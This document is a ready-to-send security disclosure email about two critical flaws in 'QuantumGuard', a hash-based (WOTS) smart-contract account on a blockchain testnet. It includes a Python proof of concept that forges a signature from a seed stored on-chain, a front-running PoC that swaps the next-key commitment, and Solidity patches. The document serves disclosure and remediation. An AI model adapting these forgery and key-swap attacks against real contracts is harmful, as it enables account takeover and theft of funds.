# Security disclosure — ready-to-send email

**To:** QMS Builder Program team / QMS security (add the address you have been
contacting; cc yourself)
**Subject:** `QuantumGuard security disclosure — two critical flaws in our WOTS account on QMS Testnet 2 (PoC + patches + v2 release)`

---

Hi QMS team,

I'm the builder behind **QuantumGuard** (QMS Builder Program applicant): a
hash-based (WOTS, w = 8) account on QMS Testnet 2 that executes calls after a
post-quantum signature instead of ECDSA. Because KZG is still inactive on QMS
v1, hash-based signatures remain the only post-quantum family that can be
verified on-chain, so I reviewed our first contract build carefully before
asking anyone to rely on it.

That review found **two critical flaws** in our v1 contract. Both are fixed,
the fixed contract is deployed and source-verified, and I'm sharing the full
details because the same patterns apply to any hash-based account built on QMS
v1. No user funds are at risk on our side (testnet only), but the old source
should not be treated as a reference implementation.

- **Old README address** `0xdF59d13E03928a95A6A9BA5c9c1E815976D64778` — wiped
  by the Testnet 2 reset, no code today.
- **Superseded v2 candidate** `0x947bB0BD8c83e25425E746bA1f6E18Ae62559871` —
  verified but retired (see note at the end).
- **Current live v2:** `0x998CD3e6540bd9EdF2eaD2216B25203d1E15017f`
  ([QMSScan](https://testnet.qmsscan.io/address/0x998CD3e6540bd9EdF2eaD2216B25203d1E15017f),
  source verified)

---

## 1. CRIT-1 (critical) — WOTS signing seed stored on-chain

**Affected:** `PQAccount.sol`, `qg.py` in the first v1 build.

`PQAccount` declared `bytes32 public seed` and `bytes32 public nextSeed`, emitted
`nextSeed` in `KeyRotated`, and the off-chain signer derived every private chain
value from that same seed:

```
priv[i] = keccak256(seed || i)
sig[i]  = step^{d[i]}(priv[i])
```

Verification needed `seed` to recompute the chain, so **the verifier key and the
signing key were the same 32 bytes**. Anyone could read `seed()` with a normal
`eth_call`, derive the 34 private base values, sign any digest, and call
`execute`. Rotating didn't help: `nextSeed` was stored and emitted before it
became active.

**PoC (simulation against the compiled bytecode, no funds moved):**

`VICTIM` below is `0x5c567443D6C63Db7403Ee023070312b0ff1A5561`, one of my
Testnet 2 wallets (~9.97 QMS as a plain EOA). It is used as an illustrative
address only: the simulation fabricates the contract storage with `state
override` in a local `eth_call`, needs no private key, and sends no
transaction. The real wallet is untouched; the flaw only affects funds held
inside a vulnerable `PQAccount`.

```python
# pip install web3 eth-account py-solc-x
import json, qg
from web3 import Web3

w3 = qg.w3conn()                       # QMS Testnet 2, chain 19480
art = json.load(open("build/out.json"))["contracts"]["PQAccount.sol"]["PQAccount"]
runtime, abi = "0x" + art["evm"]["deployedBytecode"]["object"], art["abi"]

VICTIM = Web3.to_checksum_address("0x5c567443D6C63Db7403Ee023070312b0ff1A5561")
ATTACKER = Web3.to_checksum_address("0x2222222222222222222222222222222222222222")
cur, nxt = qg.keygen(), qg.keygen()
slot = lambda i: "0x" + i.to_bytes(32, "big").hex()

# victim state: storage slot 3 is `seed` (public getter seed())
storage = {
    slot(0): "0x" + "00"*12 + "82a1379ce01fa8f6876c42cc046141c08a7f6c8b",  # deployer
    slot(1): "0x" + cur["public_hash"],   # currentKeyHash
    slot(2): "0x" + nxt["public_hash"],   # nextKeyHash
    slot(3): "0x" + cur["seed"],          # seed  <-- readable by anyone
    slot(4): "0x" + "00"*32,              # nonce
    slot(5): "0x" + "00"*32,              # locked
}
c = w3.eth.contract(address=VICTIM, abi=abi)

# attacker only knows the public seed from storage / seed()
stolen = qg.keygen(bytes.fromhex(cur["seed"]))
assert stolen["private"] == cur["private"]       # secret recovered from public data

target = Web3.to_checksum_address("0x000000000000000000000000000000000000dEaD")
digest = qg.action_digest(19480, VICTIM, target, 0, b"", 0, nxt["public_hash"])
sig = qg.sign(stolen, digest)

data = c.functions.execute(
    target, 0, b"", 0, sig, bytes.fromhex(stolen["public"]),
    bytes.fromhex(nxt["public_hash"])
)._encode_transaction_data()

# simulate with state override; no tx sent
out = w3.eth.call({"from": ATTACKER, "to": VICTIM, "data": data},
                  state_override={VICTIM: {"code": runtime, "stateDiff": storage}})
print("ACCEPTED ->", out.hex())        # returns 0x (success) -> forged signature accepted
```

Observed result: `ACCEPTED -> 0x` (full account takeover; an attacker can drain
or execute arbitrary calls).

**Patch:** the hash chain no longer needs any secret on-chain — use public
domain separation and keep only the public endpoints:

```solidity
bytes10 internal constant DOMAIN = "QG-WOTS-v2";
function step(uint8 index, bytes32 prev) internal pure returns (bytes32) {
    return keccak256(abi.encodePacked(DOMAIN, index, prev));
}
```

`PQAccount` drops `seed`/`nextSeed` storage and event fields entirely;
`WOTSVerifier.verify(digest, signature, publicKey)` only needs the public key.
Off-chain, the secret seed stays in the local state file and is never sent.

---

## 2. CRIT-2 (critical) — next-key commitment outside the signed digest

**Affected:** `PQAccount.execute` / `actionDigest` in v1.

`execute(..., newNextHash, newNextSeed)` verified the signature over

```
keccak256(abi.encode(chainid, address(this), target, value, keccak256(data), n))
```

and then wrote the **caller-supplied** `newNextHash`/`newNextSeed`. A relayer or
miner could see the owner's tx in the mempool, resubmit the identical signature
and `publicKey`, swap in its own `newNextHash`/`newNextSeed`, and succeed. The
pre-committed `nextKeyHash` becomes current as expected, but the key after it
is now attacker-owned; the owner's next action promotes the attacker's key to
current.

**PoC:** same harness as above, one line changes — the owner signs with
`newNextHash = X`, the attacker submits the same `signature`/`publicKey` with
`newNextHash = Y` (and could also set the seed field in v1):

```python
x, y = qg.keygen(), qg.keygen()
digest = qg.action_digest(19480, VICTIM, target, 0, b"", 0, x["public_hash"])  # owner signed X
sig = qg.sign(cur, digest)
data = c.functions.execute(target, 0, b"", 0, sig, bytes.fromhex(cur["public"]),
                           bytes.fromhex(y["public_hash"]))._encode_transaction_data()  # attacker sends Y
```

Observed result on the v1 bytecode: **ACCEPTED** for `Y != X`.

**Patch:** bind the commitment into the digest:

```solidity
function actionDigest(address target, uint256 value, bytes calldata data,
                      uint256 n, bytes32 newNextHash) public view returns (bytes32) {
    return keccak256(abi.encode(
        block.chainid, address(this), target, value, keccak256(data), n, newNextHash
    ));
}
```

`execute` drops the seed parameter and rejects `newNextHash == 0`; the
constructor rejects zero `currentHash`/`nextHash`.

Retest against the fixed bytecode: honest signature → `ACCEPTED`; foreign-key
forgery → revert `BadSignature`; same signature with swapped `newNextHash` →
revert `BadSignature`.

---

## 3. Lower-severity fixes

- **Non-standard checksum** — v1 multiplied the checksum by 8 (`csum << 3`).
  Not exploitable, but incompatible with standard WOTS. v2 uses the plain
  base-256 checksum.
- **Zero next key** — v1 constructor accepted `nextHash = 0`, which bricked the
  account after one execute. v2 rejects zero keys at deploy and per execution.
- **Secret in event** — v1 `KeyRotated` emitted `newNextSeed`; removed in v2.

---

## 4. Remediation status on QMS Testnet 2 (chain 19480)

Contract: **`0x998CD3e6540bd9EdF2eaD2216B25203d1E15017f`**, source verified on
QMSScan (solc 0.8.26, optimizer 200, standard JSON input).

| Action | Tx | Block | Gas |
|---|---|---|---|
| Deploy | `dfcd83a196482cea73427ce1994941861381d484f47e1c3bcaae38d1bf969b65` | 189273 | 1,070,983 |
| Execute (nonce 2 → 3, demo video) | `c156d8e4fae7c9861812b7976371905841045d2a84da49389fa09912ee484e8a` | 189380 | 343,325 |
| Execute (nonce 1 → 2) | `3b692c0db6cdf869e6c37c6857fab68066260e906944b964b4e30debdb0af705` | 189353 | 327,701 |

`verify_account.py` reports the local key hash matches `currentKeyHash()` after
each rotation (`nonce() = 2`, `locked() = false`). The repo README, application
draft, verification settings and demo video have been updated to the new
address and txs.

**Note on the intermediate address:** `0x947bB0BD8c83e25425E746bA1f6E18Ae62559871`
was deployed and verified before I caught a bug in our **demo recorder**
(`demo/record.py`): after a successful execute it promoted the freshly
generated key to `current` instead of promoting the pre-committed `next` key,
which desynced the local state and bricked that test account. The recorder is
fixed, and the bricked address should be ignored.

**Why I'm emailing:** sharing the findings and fixes in case they are useful
as a reference for other hash-based accounts on QMS v1, and so the builder
program review references the corrected contract. I'm happy to provide the
full report (`CRITICAL_FINDINGS.md`), the test harness, or walk through the
fixes. If you maintain a disclosure/security list, please count this as a
self-disclosure with remediation already deployed.

Thanks,
`<your name>`
QuantumGuard — `<github link>` / `<X handle>`
